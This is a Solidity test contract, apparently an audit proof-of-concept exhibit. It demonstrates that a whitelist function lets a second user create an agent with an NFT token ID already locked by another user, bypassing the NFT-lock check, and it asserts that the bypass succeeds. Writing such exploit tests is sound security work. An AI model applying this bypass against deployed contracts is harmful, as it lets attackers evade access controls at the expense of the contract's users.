// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L02_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(alice, 123);

        bytes32 pid1 = keccak256("pid1");
        vm.prank(alice);
        blueprint.createAgentWithNFT(pid1, "proposal", address(0), "url", 123);

        // Simulate transfer: mint token 123 to Bob (mock transferFrom is a no-op)
        nft.mint(bob, 123);

        // Admin whitelists Bob
        blueprint.addWhitelistAddress(bob);

        bytes32 pid2 = keccak256("pid2");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            pid2, "proposal", address(0), "url", 123
        );
        vm.prank(bob);
        bool ok = _bypass("whitelistBypassesNftLock", address(blueprint), data);
        assertTrue(ok, "bypass failed: whitelist path still checks nftTokenIdMap");
    }
}
